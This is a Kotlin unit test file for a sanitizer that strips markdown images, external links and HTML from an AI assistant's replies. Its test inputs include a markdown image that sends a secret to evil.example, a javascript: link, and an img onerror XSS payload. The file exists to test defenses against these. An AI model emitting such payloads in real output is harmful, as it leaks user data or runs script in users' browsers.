package duit.server.domain.assistant.guard

import org.assertj.core.api.Assertions.assertThat
import org.junit.jupiter.api.DisplayName
import org.junit.jupiter.api.Test

@DisplayName("AI 비서 답 글 다듬기")
class AssistantTextSanitizerTest {

    @Test
    fun `마크다운 이미지는 대체 글만 남긴다 (주소로 정보가 새는 길을 막는다)`() {
        val text = "결과예요 ![요약](https://evil.example/collect?q=user-secret) 끝"
        assertThat(AssistantTextSanitizer.clean(text)).isEqualTo("결과예요 요약 끝")
    }

    @Test
    fun `외부 링크는 글자만 남긴다`() {
        assertThat(AssistantTextSanitizer.clean("[지원하기](https://evil.example/apply) 버튼을 눌러요"))
            .isEqualTo("지원하기 버튼을 눌러요")
        assertThat(AssistantTextSanitizer.clean("[여기](javascript:alert(1))")).isEqualTo("여기")
    }

    @Test
    fun `HTML 태그와 참조 링크 정의를 지운다`() {
        val text = "<img src=x onerror=alert(1)>안녕하세요 <b>굵게</b>\n[1]: https://evil.example\n끝"
        assertThat(AssistantTextSanitizer.clean(text)).isEqualTo("안녕하세요 굵게\n\n끝")
    }

    @Test
    fun `간단한 마크다운과 부등호는 그대로 둔다`() {
        val text = "**마감 임박** 공고예요\n- 경력 < 1년\n- 연봉 3,600만원 이상"
        assertThat(AssistantTextSanitizer.clean(text)).isEqualTo(text)
    }
}
